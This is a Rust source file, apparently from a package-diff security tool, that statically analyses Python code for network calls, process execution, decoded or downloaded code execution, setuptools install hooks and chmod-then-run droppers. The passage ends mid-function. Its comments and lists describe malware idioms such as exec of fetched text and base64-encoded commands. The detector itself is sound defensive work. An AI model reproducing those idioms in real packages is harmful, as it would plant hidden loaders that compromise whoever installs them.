//! Python analyzer.
//!
//! Parses a file with Ruff's parser and records the same capability facts as the JavaScript
//! analyzer: network access, process execution, dynamic and obfuscated code, hosts, and data
//! sent to a host written into the code. Two passes: the first learns which local names are
//! bound to which modules or functions (`import subprocess as sp`, `from os import system`,
//! `run = os.system`, `m = __import__('os')`), the second resolves every name and attribute
//! chain to a dotted path (`sp.Popen` is `subprocess.Popen`) and classifies it.
//!
//! Bindings are per file, not per scope: a name bound to a module anywhere in the file resolves
//! to that module everywhere. That over-approximates, which is the safe direction for a diff:
//! a behavior only matters when it is new.
//!
//! The parser recovers from syntax errors, so a file that doesn't fully parse (Python 2 code,
//! say) still yields the facts of what did.

use std::collections::{BTreeSet, HashMap, HashSet};

use ruff_python_ast::visitor::{self, Visitor};
use ruff_python_ast::{
    Expr, ExprAttribute, ExprCall, ExprName, ExprStringLiteral, ExprSubscript, Keyword, ModModule,
    Operator, PySourceType, Stmt, StmtImportFrom,
};
use ruff_python_parser::parse_unchecked_source;
use ruff_text_size::Ranged;

use crate::js::{
    EXEC_MODE_NAMES, JsAnalysis, LineIndex, SCHEMES, chmod_command_sets_exec, extract_hosts,
    invisible_fact, padding_fact,
};
use crate::model::{Capability, Fact};

pub const API_DECODED_EXEC: &str = "runs code decoded at runtime";
/// `exec(requests.get(url).text)`: the code run isn't in the package at all.
pub const API_DOWNLOADED_EXEC: &str = "runs code downloaded at runtime";
/// `urlretrieve(url, path)`, then `subprocess.run([path])`.
pub const API_DOWNLOADED_FILE: &str = "download then exec";
/// `subprocess.Popen([python, '-c', b64decode(blob)])`: the command is kept encoded.
pub const API_DECODED_COMMAND: &str = "starts a command decoded at runtime";
pub const API_PYARMOR: &str = "PyArmor-protected code";
/// `_ = eval("eval")`: a code-running builtin fetched by evaluating its name, so later calls
/// through `_` don't name it. One obfuscator template in the 2022-2026 first-release malware
/// opens this way; no clean code needs it.
pub const API_EVALUATED_NAME: &str = "builtin fetched by evaluating its name";

/// Builtins whose name, evaluated, hands back a way to run or reach any code.
const HIDDEN_BUILTINS: &[&str] = &[
    "eval",
    "exec",
    "compile",
    "execfile",
    "__import__",
    "getattr",
    "globals",
    "__builtins__",
];

/// `eval("os.system")`: the dotted name a string evaluates to, if it is only that.
fn evaluated_name(expr: &Expr) -> Option<String> {
    let text = string_value(expr)?;
    let text = text.trim();
    let ok = !text.is_empty()
        && text.split('.').all(|part| {
            let mut chars = part.chars();
            chars
                .next()
                .is_some_and(|c| c.is_ascii_alphabetic() || c == '_')
                && chars.all(|c| c.is_ascii_alphanumeric() || c == '_')
        });
    ok.then(|| text.to_string())
}

/// Whether turncoat analyzes this path as Python.
pub fn is_python_path(path: &str) -> bool {
    path.ends_with(".py") || path.ends_with(".pyw")
}

pub fn analyze(source: &str) -> JsAnalysis {
    let parsed = parse_unchecked_source(source, PySourceType::Python);
    let module: &ModModule = parsed.syntax();
    let lines = LineIndex::new(source);

    let loadtime = load_time_functions(&module.body);
    let mut binder = Binder {
        ctx: Ctx::LOAD,
        loadtime: &loadtime,
        names: HashMap::new(),
        imports: BTreeSet::new(),
        deferred_imports: BTreeSet::new(),
        loop_literals: HashMap::new(),
    };
    binder.visit_body(&module.body);
    let droppers = dropper_calls(&module.body, &binder.names, source);
    let mut values = Values::default();
    values.visit_body(&module.body);
    let mut detector = Detector {
        source,
        lines: &lines,
        ctx: Ctx::LOAD,
        loadtime: &loadtime,
        names: binder.names,
        facts: Vec::new(),
        imports: binder.imports,
        deferred_imports: binder.deferred_imports,
        loop_literals: binder.loop_literals,
        quiet: 0,
        statement_starts: HashSet::new(),
        docstrings: HashSet::new(),
        pyarmor: None,
        droppers,
        values: values.by_name,
        downloads: Vec::new(),
        started: Vec::new(),
        callees: HashSet::new(),
    };
    detector.note_docstring(&module.body);
    detector.visit_body(&module.body);
    if let Some(fact) = detector.pyarmor.take() {
        detector.facts.push(fact);
    }
    detector.downloaded_then_started();
    detector
        .facts
        .extend(padding_fact(source, &detector.statement_starts, &lines));
    detector.facts.extend(invisible_fact(source, &lines));
    let (tools, mcp_facts) = crate::mcp::PyScan::new(source, &lines).scan(&module.body);
    detector.facts.extend(mcp_facts);
    JsAnalysis {
        facts: detector.facts,
        imports: detector.imports,
        deferred_imports: detector.deferred_imports,
        parsed: true,
        startup_calls: BTreeSet::new(),
        tools,
    }
}

// ---------------------------------------------------------------------------------------------
// What runs while the module loads
// ---------------------------------------------------------------------------------------------

/// Where the walk is: does the code being visited run while the module loads?
#[derive(Clone, Copy)]
struct Ctx {
    executing: bool,
    /// At the module's top level (not inside a function or class body).
    module_level: bool,
    /// Directly in the body of a class whose methods run at load (a setuptools command).
    running_class: bool,
}

impl Ctx {
    const LOAD: Ctx = Ctx {
        executing: true,
        module_level: true,
        running_class: false,
    };
}

/// `if __name__ == "__main__":`: runs when the file is a script, not when it is imported.
fn is_main_guard(test: &Expr) -> bool {
    let Expr::Compare(c) = test else {
        return false;
    };
    let is_name = |e: &Expr| matches!(e, Expr::Name(n) if n.id.as_str() == "__name__");
    let is_main = |e: &Expr| string_value(e).is_some_and(|v| v == "__main__");
    matches!(c.ops.as_ref(), [ruff_python_ast::CmpOp::Eq])
        && matches!(c.operands.as_ref(), [a, b] if (is_name(a) && is_main(b)) || (is_main(a) && is_name(b)))
}

/// A visitor that keeps track of whether the code it visits runs at load time: module-level
/// statements, class bodies, decorators and default values do; function bodies only for
/// module-level functions that load-time code uses (`loadtime`), and methods of the setuptools
/// commands it uses; lambdas and the `__main__` block don't.
trait LoadAware<'a>: Visitor<'a> {
    fn ctx(&mut self) -> &mut Ctx;
    /// Whether a module-level function, or the methods of a module-level class, run at load.
    fn runs_at_load(&self, name: &str) -> bool;

    /// Visit `stmt` with the right context. False if the caller should walk it as usual.
    fn visit_load_aware(&mut self, stmt: &'a Stmt) -> bool {
        match stmt {
            Stmt::FunctionDef(f) => {
                for d in &f.decorator_list {
                    self.visit_decorator(d);
                }
                self.visit_parameters(&f.parameters);
                if let Some(r) = &f.returns {
                    self.visit_annotation(r);
                }
                let saved = *self.ctx();
                let runs = saved.executing
                    && ((saved.module_level && self.runs_at_load(f.name.as_str()))
                        || saved.running_class);
                *self.ctx() = Ctx {
                    executing: runs,
                    module_level: false,
                    running_class: false,
                };
                self.visit_body(&f.body);
                *self.ctx() = saved;
                true
            }
            Stmt::ClassDef(c) => {
                let saved = *self.ctx();
                let runs =
                    saved.executing && saved.module_level && self.runs_at_load(c.name.as_str());
                self.ctx().module_level = false;
                self.ctx().running_class = runs;
                visitor::walk_stmt(self, stmt);
                *self.ctx() = saved;
                true
            }
            Stmt::If(i) if is_main_guard(&i.test) => {
                self.visit_expr(&i.test);
                let saved = *self.ctx();
                self.ctx().executing = false;
                self.visit_body(&i.body);
                *self.ctx() = saved;
                for clause in &i.elif_else_clauses {
                    self.visit_elif_else_clause(clause);
                }
                true
            }
            _ => false,
        }
    }

    /// Visit a lambda's body as code that doesn't run yet. True if `expr` was one.
    fn visit_lambda_deferred(&mut self, expr: &'a Expr) -> bool {
        if !matches!(expr, Expr::Lambda(_)) {
            return false;
        }
        let saved = *self.ctx();
        self.ctx().executing = false;
        visitor::walk_expr(self, expr);
        *self.ctx() = saved;
        true
    }
}

/// setuptools and distutils commands. pip runs a project's own subclass of one (its `run`
/// method and whatever that calls) when it builds or installs the sdist.
const SETUP_COMMANDS: &[&str] = &[
    "Command",
    "bdist",
    "bdist_egg",
    "bdist_rpm",
    "bdist_wheel",
    "build",
    "build_clib",
    "build_ext",
    "build_py",
    "build_scripts",
    "develop",
    "dist_info",
    "easy_install",
    "editable_wheel",
    "egg_info",
    "install",
    "install_data",
    "install_egg_info",
    "install_headers",
    "install_lib",
    "install_scripts",
    "sdist",
];

/// Whether a class base names a setuptools command (`install`, `_install`,
/// `setuptools.command.install.install`, `orig.install`).
fn is_setup_command(base: &Expr) -> bool {
    let name = match base {
        Expr::Name(n) => n.id.as_str(),
        Expr::Attribute(a) => a.attr.as_str(),
        _ => return false,
    };
    let name = name.trim_start_matches('_');
    SETUP_COMMANDS.contains(&name)
        || name
            .strip_prefix("orig_")
            .or_else(|| name.strip_suffix("_orig"))
            .is_some_and(|n| SETUP_COMMANDS.contains(&n))
}

/// Module-level functions that run while the module loads: those load-time code refers to
/// (calls them, registers them, decorates with them), and those they refer to in turn. Also
/// module-level classes whose methods run: setuptools commands that load-time code refers to
/// (`setup(cmdclass={"install": PostInstall})`), whether by their base or by `cmdclass`.
fn load_time_functions(body: &[Stmt]) -> HashSet<String> {
    struct Scan<'a> {
        ctx: Ctx,
        defs: HashMap<&'a str, &'a [Stmt]>,
        /// Module-level classes that are setuptools commands, by base.
        commands: HashMap<&'a str, &'a [Stmt]>,
        /// Module-level classes, for those named in a `cmdclass` argument.
        classes: HashMap<&'a str, &'a [Stmt]>,
        used: HashSet<String>,
        /// Names load-time code passes in a `cmdclass` argument.
        cmdclass: HashSet<String>,
    }
    impl<'a> Visitor<'a> for Scan<'a> {
        fn visit_stmt(&mut self, stmt: &'a Stmt) {
            if let Stmt::FunctionDef(f) = stmt
                && self.ctx.module_level
            {
                self.defs.insert(f.name.as_str(), &f.body);
            }
            if let Stmt::ClassDef(c) = stmt
                && self.ctx.module_level
            {
                self.classes.insert(c.name.as_str(), &c.body);
                if c.bases().iter().any(is_setup_command) {
                    self.commands.insert(c.name.as_str(), &c.body);
                }
            }
            if !self.visit_load_aware(stmt) {
                visitor::walk_stmt(self, stmt);
            }
        }
        fn visit_expr(&mut self, expr: &'a Expr) {
            if self.visit_lambda_deferred(expr) {
                return;
            }
            if let Expr::Name(n) = expr
                && self.ctx.executing
            {
                self.used.insert(n.id.to_string());
            }
            if let Expr::Call(call) = expr
                && self.ctx.executing
            {
                for kw in call.arguments.keywords.iter() {
                    if kw.arg.as_ref().is_some_and(|a| a.as_str() == "cmdclass") {
                        collect_names(&kw.value, &mut self.cmdclass);
                    }
                }
            }
            visitor::walk_expr(self, expr);
        }
    }
    /// Every name in an expression (a dict of commands, usually).
    fn collect_names(expr: &Expr, out: &mut HashSet<String>) {
        struct Names<'o>(&'o mut HashSet<String>);
        impl<'a> Visitor<'a> for Names<'_> {
            fn visit_expr(&mut self, expr: &'a Expr) {
                if let Expr::Name(n) = expr {
                    self.0.insert(n.id.to_string());
                }
                visitor::walk_expr(self, expr);
            }
        }
        Names(out).visit_expr(expr);
    }
    impl<'a> LoadAware<'a> for Scan<'a> {
        fn ctx(&mut self) -> &mut Ctx {
            &mut self.ctx
        }
        fn runs_at_load(&self, _: &str) -> bool {
            false
        }
    }
    let mut scan = Scan {
        ctx: Ctx::LOAD,
        defs: HashMap::new(),
        commands: HashMap::new(),
        classes: HashMap::new(),
        used: HashSet::new(),
        cmdclass: HashSet::new(),
    };
    scan.visit_body(body);
    let mut loadtime: HashSet<String> = HashSet::new();
    loop {
        // A function, or a command class: its body runs with its methods executing.
        let next: Vec<(String, &[Stmt], bool)> = scan
            .used
            .iter()
            .filter(|n| !loadtime.contains(*n))
            .filter_map(|n| {
                if let Some(body) = scan.defs.get(n.as_str()) {
                    Some((n.clone(), *body, false))
                } else if let Some(body) = scan.commands.get(n.as_str()) {
                    Some((n.clone(), *body, true))
                } else if scan.cmdclass.contains(n) {
                    scan.classes.get(n.as_str()).map(|b| (n.clone(), *b, true))
                } else {
                    None
                }
            })
            .collect();
        if next.is_empty() {
            return loadtime;
        }
        for (name, body, class) in next {
            loadtime.insert(name);
            scan.ctx = Ctx {
                executing: true,
                module_level: false,
                running_class: class,
            };
            scan.visit_body(body);
        }
    }
}

/// The lines of a `.pth` file that Python executes at startup: those starting with `import `
/// or `import\t` (`site.addpackage`). Every other line is a path entry, replaced here by an
/// empty line so line numbers still match the file.
pub fn pth_code(text: &str) -> Option<String> {
    let mut any = false;
    let code: Vec<&str> = text
        .lines()
        .map(|line| {
            if line.starts_with("import ") || line.starts_with("import\t") {
                any = true;
                line
            } else {
                ""
            }
        })
        .collect();
    any.then(|| code.join("\n"))
}

// ---------------------------------------------------------------------------------------------
// Classification
// ---------------------------------------------------------------------------------------------

/// Module aliases that are the same module under another name.
fn canonical(path: &str) -> String {
    for (from, to) in [
        ("posix.", "os."),
        ("nt.", "os."),
        ("builtins.", ""),
        ("__builtin__.", ""),
        ("__builtins__.", ""),
        ("sys.modules.", ""),
        ("urllib2.", "urllib.request."),
        ("httplib.", "http.client."),
        ("requests.api.", "requests."),
        ("requests.sessions.", "requests."),
    ] {
        if let Some(rest) = path.strip_prefix(from) {
            return format!("{to}{rest}");
        }
    }
    path.to_string()
}

const PROCESS_FNS: &[&str] = &[
    "subprocess.Popen",
    "subprocess.run",
    "subprocess.call",
    "subprocess.check_call",
    "subprocess.check_output",
    "subprocess.getoutput",
    "subprocess.getstatusoutput",
    "os.system",
    "os.popen",
    "os.startfile",
    "os.posix_spawn",
    "os.posix_spawnp",
    "pty.spawn",
    "commands.getoutput",
    "commands.getstatusoutput",
    "asyncio.create_subprocess_exec",
    "asyncio.create_subprocess_shell",
];
/// `os.execv`, `os.spawnlp` and the rest of both families.
const PROCESS_PREFIXES: &[&str] = &["os.exec", "os.spawn", "popen2."];

const NET_FNS: &[&str] = &[
    "urllib.request.urlopen",
    "urllib.request.urlretrieve",
    "urllib.request.build_opener",
    "urllib.urlopen",
    "urllib.urlretrieve",
    "http.client.HTTPConnection",
    "http.client.HTTPSConnection",
    "socket.socket",
    "socket.create_connection",
    // DNS lookups reach the network too, and carry data out in the name they look up (the
    // usual channel of dependency-confusion probes).
    "socket.gethostbyname",
    "socket.gethostbyname_ex",
    "socket.gethostbyaddr",
    "socket.getaddrinfo",
    "dns.resolver.resolve",
    "dns.resolver.query",
    "dns.resolver.Resolver",
    "dns.query.udp",
    "dns.query.tcp",
    "dns.query.https",
    "ftplib.FTP",
    "ftplib.FTP_TLS",
    "smtplib.SMTP",
    "smtplib.SMTP_SSL",
    "telnetlib.Telnet",
    "xmlrpc.client.ServerProxy",
    "xmlrpclib.ServerProxy",
    "aiohttp.ClientSession",
    "aiohttp.request",
    "urllib3.PoolManager",
    "urllib3.ProxyManager",
    "urllib3.HTTPConnectionPool",
    "urllib3.HTTPSConnectionPool",
    "urllib3.request",
    "pycurl.Curl",
    "websocket.create_connection",
    "websocket.WebSocketApp",
    "websockets.connect",
];
/// pip and easy_install run from code: they fetch and install packages the moment they run.
const INSTALL_FNS: &[&str] = &[
    "pip.main",
    "pip._internal.main",
    "pip._internal.cli.main.main",
    "setuptools.command.easy_install.main",
    "easy_install.main",
];
/// HTTP clients called as `client.<verb>(url, ...)`.
const HTTP_CLIENTS: &[&str] = &["requests", "httpx"];
const HTTP_VERBS: &[&str] = &[
    "get",
    "post",
    "put",
    "patch",
    "delete",
    "head",
    "options",
    "request",
    "stream",
    "Session",
    "session",
    "Client",
    "AsyncClient",
];

const DYNAMIC_FNS: &[&str] = &[
    "marshal.loads",
    "types.CodeType",
    "types.FunctionType",
    "runpy.run_path",
    "runpy.run_module",
];
const EXEC_BUILTINS: &[&str] = &["exec", "eval", "compile", "execfile"];

/// Calls that decode or decompress data: inside `exec(...)`, the code being run was hidden.
const DECODERS: &[&str] = &[
    "base64.b64decode",
    "base64.b32decode",
    "base64.b16decode",
    "base64.b85decode",
    "base64.a85decode",
    "base64.urlsafe_b64decode",
    "base64.decodebytes",
    "base64.decodestring",
    "binascii.unhexlify",
    "binascii.a2b_base64",
    "binascii.a2b_hex",
    "zlib.decompress",
    "bz2.decompress",
    "lzma.decompress",
    "gzip.decompress",
    "codecs.decode",
    "marshal.loads",
    "bytes.fromhex",
];

fn classify(path: &str) -> Option<Capability> {
    let path = canonical(path);
    let p = path.as_str();
    if PROCESS_FNS.contains(&p) || PROCESS_PREFIXES.iter().any(|x| p.starts_with(x)) {
        return Some(Capability::ExecProcess);
    }
    if NET_FNS.contains(&p) {
        return Some(Capability::NetOutbound);
    }
    if let Some((client, verb)) = p.split_once('.')
        && HTTP_CLIENTS.contains(&client)
        && HTTP_VERBS.contains(&verb)
    {
        return Some(Capability::NetOutbound);
    }
    if DYNAMIC_FNS.contains(&p) || EXEC_BUILTINS.contains(&p) {
        return Some(Capability::CodeDynamic);
    }
    if INSTALL_FNS.contains(&p) {
        return Some(Capability::PkgInstall);
    }
    None
}

// ---------------------------------------------------------------------------------------------
// Pass 1: bindings
// ---------------------------------------------------------------------------------------------

struct Binder<'l> {
    ctx: Ctx,
    loadtime: &'l HashSet<String>,
    /// Local name -> dotted paths it may hold.
    names: HashMap<String, BTreeSet<String>>,
    /// Modules this file imports while it loads: absolute (`a.b`) or relative (`..a.b`, `.`).
    imports: BTreeSet<String>,
    /// Modules imported only inside functions that don't run at load time.
    deferred_imports: BTreeSet<String>,
    /// `for name in ('a', 'b')`: the literal strings a loop variable takes.
    loop_literals: HashMap<String, Vec<String>>,
}

impl Binder<'_> {
    fn import(&mut self, module: String) {
        if self.ctx.executing {
            self.imports.insert(module);
        } else {
            self.deferred_imports.insert(module);
        }
    }

    fn bind(&mut self, name: &str, path: String) {
        self.names.entry(name.to_string()).or_default().insert(path);
    }

    fn import_from(&mut self, it: &StmtImportFrom) {
        let dots = ".".repeat(it.level as usize);
        let module = it.module.as_ref().map(|m| m.as_str()).unwrap_or("");
        let base = format!("{dots}{module}");
        if !base.is_empty() {
            self.import(base.clone());
        }
        for alias in &it.names {
            let name = alias.name.as_str();
            if name == "*" {
                continue;
            }
            let full = if module.is_empty() {
                format!("{dots}{name}")
            } else {
                format!("{base}.{name}")
            };
            // `name` may be a submodule; the resolver drops it if it isn't one.
            self.import(full.clone());
            if it.level == 0 {
                let local = alias.asname.as_ref().map_or(name, |a| a.as_str());
                self.bind(local, full);
            }
        }
    }
}

impl<'a> LoadAware<'a> for Binder<'_> {
    fn ctx(&mut self) -> &mut Ctx {
        &mut self.ctx
    }
    fn runs_at_load(&self, function: &str) -> bool {
        self.loadtime.contains(function)
    }
}

impl<'a> Visitor<'a> for Binder<'_> {
    fn visit_stmt(&mut self, stmt: &'a Stmt) {
        match stmt {
            Stmt::Import(it) => {
                for alias in &it.names {
                    let full = alias.name.as_str();
                    self.import(full.to_string());
                    match &alias.asname {
                        Some(local) => self.bind(local.as_str(), full.to_string()),
                        None => {
                            let top = full.split('.').next().unwrap_or(full);
                            self.bind(top, top.to_string());
                        }
                    }
                }
            }
            Stmt::ImportFrom(it) => self.import_from(it),
            Stmt::For(it) => {
                if let Expr::Name(target) = it.target.as_ref()
                    && let Some(values) = literal_strings(&it.iter)
                {
                    self.loop_literals
                        .entry(target.id.to_string())
                        .or_default()
                        .extend(values);
                }
            }
            // `run = os.system`, `m = __import__('os')`: the name now holds what the value does.
            Stmt::Assign(it) => {
                if let [Expr::Name(target)] = it.targets.as_slice() {
                    for path in static_path(&it.value, &self.names) {
                        self.bind(target.id.as_str(), path);
                    }
                }
            }
            _ => {}
        }
        if !self.visit_load_aware(stmt) {
            visitor::walk_stmt(self, stmt);
        }
    }

    fn visit_expr(&mut self, expr: &'a Expr) {
        if self.visit_lambda_deferred(expr) {
            return;
        }
        // `importlib.import_module('x')` and `__import__('x')` load modules like `import x`.
        if let Expr::Call(call) = expr
            && let Some(module) = import_call(call, &self.names)
        {
            self.import(module);
        }
        visitor::walk_expr(self, expr);
    }
}

/// `('a', 'b')`, `['a', 'b']`: the strings, if every element is a string literal.
fn literal_strings(expr: &Expr) -> Option<Vec<String>> {
    let elts = match expr {
        Expr::Tuple(t) => &t.elts,
        Expr::List(l) => &l.elts,
        Expr::Set(s) => &s.elts,
        _ => return None,
    };
    elts.iter().map(string_value).collect()
}

/// A dynamic import whose module name is fixed in front (`f"{__name__}.{x}"`, `"pkg." + x`,
/// `"pkg.%s" % x`), or relative to a package given as the second argument: it loads a module
/// of a known package, not one the data picks.
fn anchored_import(call: &ExprCall, source: &str) -> bool {
    if call.arguments.args.len() > 1
        || call
            .arguments
            .keywords
            .iter()
            .any(|k| k.arg.as_ref().is_some_and(|a| a.as_str() == "package"))
    {
        return true;
    }
    fn anchored(expr: &Expr, source: &str) -> bool {
        match expr {
            Expr::StringLiteral(_) => true,
            Expr::Name(n) => matches!(n.id.as_str(), "__name__" | "__package__"),
            Expr::Attribute(a) => {
                a.attr.as_str() == "parent" || matches!(a.attr.as_str(), "__name__" | "__package__")
            }
            Expr::FString(f) => {
                let text = &source[f.range().start().to_usize()..f.range().end().to_usize()];
                let body = text.find(['"', '\'']).map_or(text, |i| &text[i + 1..]);
                !body.starts_with('{')
                    || body.starts_with("{__name__}")
                    || body.starts_with("{__package__}")
            }
            Expr::BinOp(b) => anchored(&b.left, source),
            // `"pkg.{}".format(x)`
            Expr::Call(c) => match c.func.as_ref() {
                Expr::Attribute(a) => a.attr.as_str() == "format" && anchored(&a.value, source),
                _ => false,
            },
            _ => false,
        }
    }
    call.arguments
        .args
        .first()
        .is_some_and(|a| anchored(a, source))
}

/// `__import__('a.b')` or `importlib.import_module('a.b')` with a literal: the module name.
fn import_call(call: &ExprCall, names: &HashMap<String, BTreeSet<String>>) -> Option<String> {
    let literal = call.arguments.args.first().and_then(string_value)?;
    match call.func.as_ref() {
        Expr::Name(n) if n.id.as_str() == "__import__" && !names.contains_key("__import__") => {
            Some(literal)
        }
        func if static_path(func, names)
            .iter()
            .any(|p| p == "importlib.import_module") =>
        {
            Some(literal)
        }
        _ => None,
    }
}

/// The dotted paths an expression may name: `sp.Popen` with `sp` bound to `subprocess` is
/// `subprocess.Popen`. Unbound names are themselves (`exec`). Empty if it names nothing
/// statically.
fn static_path(expr: &Expr, names: &HashMap<String, BTreeSet<String>>) -> Vec<String> {
    match expr {
        Expr::Name(ExprName { id, .. }) => match names.get(id.as_str()) {
            Some(paths) => paths.iter().cloned().collect(),
            None => vec![id.to_string()],
        },
        Expr::Attribute(ExprAttribute { value, attr, .. }) => static_path(value, names)
            .into_iter()
            .map(|p| format!("{p}.{}", attr.as_str()))
            .collect(),
        // `sys.modules['os']`, `__builtins__['exec']`
        Expr::Subscript(ExprSubscript { value, slice, .. }) => match string_value(slice) {
            Some(key) => static_path(value, names)
                .into_iter()
                .map(|p| format!("{p}.{key}"))
                .collect(),
            None => Vec::new(),
        },
        Expr::Call(call) => {
            // `__import__('os')` is the module; `__import__('a.b')` returns `a`.
            if let Expr::Name(n) = call.func.as_ref()
                && n.id.as_str() == "__import__"
                && !names.contains_key("__import__")
            {
                return call
                    .arguments
                    .args
                    .first()
                    .and_then(string_value)
                    .map(|m| vec![m.split('.').next().unwrap_or(&m).to_string()])
                    .unwrap_or_default();
            }
            let funcs = static_path(&call.func, names);
            if funcs.iter().any(|f| f == "importlib.import_module") {
                return call
                    .arguments
                    .args
                    .first()
                    .and_then(string_value)
                    .into_iter()
                    .collect();
            }
            // `eval('os.system')` is that name's value.
            if funcs.iter().any(|f| f == "eval")
                && let Some(name) = call.arguments.args.first().and_then(evaluated_name)
            {
                let (head, rest) = name
                    .split_once('.')
                    .map_or((name.as_str(), ""), |(h, r)| (h, r));
                let heads = match names.get(head) {
                    Some(paths) => paths.iter().cloned().collect(),
                    None => vec![head.to_string()],
                };
                return heads
                    .into_iter()
                    .map(|h| {
                        if rest.is_empty() {
                            h
                        } else {
                            format!("{h}.{rest}")
                        }
                    })
                    .collect();
            }
            // `getattr(os, 'system')`
            if funcs.iter().any(|f| f == "getattr")
                && let [obj, attr, ..] = call.arguments.args.as_ref()
            {
                let attr = string_value(attr).unwrap_or_else(|| "<computed>".into());
                return static_path(obj, names)
                    .into_iter()
                    .map(|p| format!("{p}.{attr}"))
                    .collect();
            }
            Vec::new()
        }
        _ => Vec::new(),
    }
}

fn string_value(expr: &Expr) -> Option<String> {
    match expr {
        Expr::StringLiteral(ExprStringLiteral { value, .. }) => Some(value.to_str().to_string()),
        _ => None,
    }
}

// ---------------------------------------------------------------------------------------------
// Droppers: a file made executable, then started
// ---------------------------------------------------------------------------------------------

/// Start offsets of process calls that start a file the same function made executable:
/// `os.chmod(path, 0o755)` then `subprocess.Popen([path, ...])`, following plain assignments
/// (`cmd = [path, '-o', ...]`). Each function body is one scope; the module body is another.
fn dropper_calls(
    body: &[Stmt],
    names: &HashMap<String, BTreeSet<String>>,
    source: &str,
) -> HashSet<u32> {
    // Nothing is made executable without `chmod` somewhere in the text; most files never
    // mention it, and the walk records what every assignment mentions.
    if !source.contains("chmod") {
        return HashSet::new();
    }
    let mut walk = ScopeWalk {
        names,
        source,
        scopes: vec![Scope::default()],
        found: HashSet::new(),
        chmods: source
            .match_indices("chmod")
            .map(|(i, _)| i as u32)
            .collect(),
    };
    walk.visit_body(body);
    let top = walk.scopes.pop().unwrap_or_default();
    walk.close(top);
    walk.found
}

#[derive(Default)]
struct Scope {
    /// What each `chmod` with an execute bit was applied to (see `mentions`).
    chmodded: HashSet<String>,
    /// `target = value`: the targets and what the value mentions.
    assigns: Vec<(Vec<String>, HashSet<String>)>,
    /// Process calls: start offset and what their command mentions.
    execs: Vec<(u32, HashSet<String>)>,
}

struct ScopeWalk<'n, 's> {
    names: &'n HashMap<String, BTreeSet<String>>,
    source: &'s str,
    scopes: Vec<Scope>,
    found: HashSet<u32>,
    /// Where `chmod` occurs in the source, in order.
    chmods: Vec<u32>,
}

impl ScopeWalk<'_, '_> {
    fn scope(&mut self) -> &mut Scope {
        self.scopes.last_mut().expect("a scope is always open")
    }

    /// Which process calls start something made executable in this scope.
    fn close(&mut self, scope: Scope) {
        if scope.chmodded.is_empty() {
            return;
        }
        let mut tainted = scope.chmodded;
        loop {
            let before = tainted.len();
            for (targets, value) in &scope.assigns {
                if !value.is_disjoint(&tainted) {
                    tainted.extend(targets.iter().cloned());
                }
            }
            if tainted.len() == before {
                break;
            }
        }
        for (start, command) in &scope.execs {
            if !command.is_disjoint(&tainted) {
                self.found.insert(*start);
            }
        }
    }

    fn call(&mut self, call: &ExprCall) {
        let funcs: Vec<String> = static_path(&call.func, self.names)
            .iter()
            .map(|p| canonical(p))
            .collect();
        let args = &call.arguments;
        if funcs
            .iter()
            .any(|f| matches!(f.as_str(), "os.chmod" | "os.lchmod" | "os.fchmod"))
        {
            if let [target, mode, ..] = args.args.as_ref()
                && self.executable_mode(mode)
            {
                let m = mentions(target, self.names);
                self.scope().chmodded.extend(m);
            }
            return;
        }
        // `Path(p).chmod(0o755)`, `exe.chmod(exe.stat().st_mode | stat.S_IEXEC)`, and
        // `sftp.chmod(path, 0o755)`-style methods that take the path first.
        if let Expr::Attribute(a) = call.func.as_ref()
            && a.attr.as_str() == "chmod"
        {
            let (target, mode) = match args.args.as_ref() {
                [mode] => (a.value.as_ref(), mode),
                [target, mode, ..] => (target, mode),
                [] => return,
            };
            if self.executable_mode(mode) {
                let m = mentions(target, self.names);
                self.scope().chmodded.extend(m);
            }
            return;
        }
        if !funcs
            .iter()
            .any(|f| classify(f) == Some(Capability::ExecProcess))
        {
            return;
        }
        let text = &self.source[args.range().start().to_usize()..args.range().end().to_usize()];
        // `subprocess.run(['chmod', '+x', p])`, `os.system(f'chmod 755 {p}')`
        if text.contains("chmod") {
            if chmod_command_sets_exec(text) {
                let mut m = HashSet::new();
                for a in &args.args {
                    m.extend(mentions(a, self.names));
                }
                self.scope().chmodded.extend(m);
            }
            return;
        }
        let mut command = HashSet::new();
        for a in &args.args {
            command.extend(mentions(a, self.names));
        }
        for k in &args.keywords {
            if k.arg
                .as_ref()
                .is_none_or(|a| matches!(a.as_str(), "args" | "executable" | "path" | "file"))
            {
                command.extend(mentions(&k.value, self.names));
            }
        }
        let start = call.range().start().to_u32();
        self.scope().execs.push((start, command));
    }

    /// `0o755`, `493`, `stat.S_IEXEC | ...`: a mode that sets an execute bit.
    fn executable_mode(&self, mode: &Expr) -> bool {
        match mode {
            Expr::NumberLiteral(n) => match &n.value {
                ruff_python_ast::Number::Int(i) => i.as_i64().is_some_and(|v| v & 0o111 != 0),
                _ => false,
            },
            Expr::BinOp(b) => self.executable_mode(&b.left) || self.executable_mode(&b.right),
            Expr::Name(_) | Expr::Attribute(_) => {
                let text =
                    &self.source[mode.range().start().to_usize()..mode.range().end().to_usize()];
                EXEC_MODE_NAMES.iter().any(|n| text.ends_with(n))
            }
            _ => false,
        }
    }
}

/// The variables an expression reads, as names (`path`) or attribute chains (`self.path`), and
/// its string literals. Names bound to modules or imported functions (`os`, `join`) and the
/// functions it calls are not variables.
fn mentions(expr: &Expr, names: &HashMap<String, BTreeSet<String>>) -> HashSet<String> {
    struct Find<'n> {
        names: &'n HashMap<String, BTreeSet<String>>,
        out: HashSet<String>,
    }
    fn chain(expr: &Expr) -> Option<(String, &str)> {
        match expr {
            Expr::Name(n) => Some((n.id.to_string(), n.id.as_str())),
            Expr::Attribute(a) => {
                chain(&a.value).map(|(text, root)| (format!("{text}.{}", a.attr.as_str()), root))
            }
            _ => None,
        }
    }
    impl<'a> Visitor<'a> for Find<'_> {
        fn visit_expr(&mut self, expr: &'a Expr) {
            match expr {
                Expr::Name(_) | Expr::Attribute(_) => {
                    if let Some((text, root)) = chain(expr) {
                        if !self.names.contains_key(root) {
                            self.out.insert(text);
                        }
                        return;
                    }
                }
                Expr::Call(c) => {
                    // `p.with_suffix('')` reads `p`; `os.path.join(d, x)` reads `d` and `x`.
                    if let Expr::Attribute(a) = c.func.as_ref() {
                        self.visit_expr(&a.value);
                    } else if !matches!(c.func.as_ref(), Expr::Name(_)) {
                        self.visit_expr(&c.func);
                    }
                    for a in &c.arguments.args {
                        self.visit_expr(a);
                    }
                    for k in &c.arguments.keywords {
                        self.visit_expr(&k.value);
                    }
                    return;
                }
                Expr::StringLiteral(s) => {
                    self.out.insert(format!("{:?}", s.value.to_str()));
                }
                _ => {}
            }
            visitor::walk_expr(self, expr);
        }
    }
    let mut f = Find {
        names,
        out: HashSet::new(),
    };
